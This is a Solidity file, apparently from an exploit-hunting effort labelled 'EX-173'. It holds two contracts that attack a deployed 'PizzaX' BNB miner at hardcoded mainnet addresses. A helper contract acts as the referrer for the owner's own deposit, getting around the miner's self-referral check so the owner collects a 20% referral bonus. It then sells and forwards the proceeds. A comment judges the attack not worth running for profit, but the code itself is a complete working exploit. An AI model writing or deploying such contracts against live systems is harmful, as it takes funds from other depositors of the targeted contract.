// SPDX-License-Identifier: MIT
pragma solidity 0.8.18;

interface IPizzaXNativeMiner {
    function buyPies(address ref) external payable;
    function sellPies() external;
}

interface IERC20Runner {
    function balanceOf(address) external view returns (uint256);
}

/// @notice Referral bonus receiver for EX-173. Is a separate address from the depositor so
/// `ref != msg.sender` passes; `sell()` immediately realizes the 20% referral credit and
/// forwards proceeds to the beneficiary.
contract ReferralSink {
    address payable public immutable beneficiary;
    IPizzaXNativeMiner constant MINER = IPizzaXNativeMiner(0x0c869D0de4F0f3119b96221C0Ef4849cb1f1E583);

    constructor(address payable _beneficiary) {
        beneficiary = _beneficiary;
    }

    receive() external payable {}

    function sell() external {
        MINER.sellPies();
        uint256 bal = address(this).balance;
        if (bal > 0) {
            (bool ok, ) = beneficiary.call{value: bal}("");
            require(ok, "forward failed");
        }
    }
}

/// @notice EX-173 runner for PizzaX native BNB miner. Owner deposits BNB via `start()`
/// through a separate referral sink, then calls `sell()` daily (accrual capped at 86400s
/// per call). VERDICT NO-GO (max net < $5 after gas/bridge). No keys in contract; owner
/// supplies BNB from its own wallet. Do not use flashloan: accrual requires >1 day.
contract PizzaXRunner {
    address payable public immutable owner;
    ReferralSink public immutable referralSink;
    IPizzaXNativeMiner constant MINER = IPizzaXNativeMiner(0x0c869D0de4F0f3119b96221C0Ef4849cb1f1E583);
    address constant MINER_OWNER = 0x699230c665aEbeF64B8bB4E9218b16cB4a5FFF0a;

    constructor() {
        owner = payable(msg.sender);
        referralSink = new ReferralSink(payable(msg.sender));
    }

    receive() external payable {}

    /// @notice Deposit BNB into the native miner and immediately realize the referral bonus.
    function start() external payable {
        require(msg.sender == owner, "owner only");
        require(msg.value > 0, "value=0");
        MINER.buyPies{value: msg.value}(address(referralSink));
        referralSink.sell(); // 20% referral credit -> beneficiary (owner)
    }

    /// @notice Accrue and sell all currently accrued pies (max 1 day per call); forward BNB to owner.
    function sell() external {
        require(msg.sender == owner, "owner only");
        MINER.sellPies();
        uint256 bal = address(this).balance;
        if (bal > 0) {
            (bool ok, ) = owner.call{value: bal}("");
            require(ok, "forward failed");
        }
    }
}
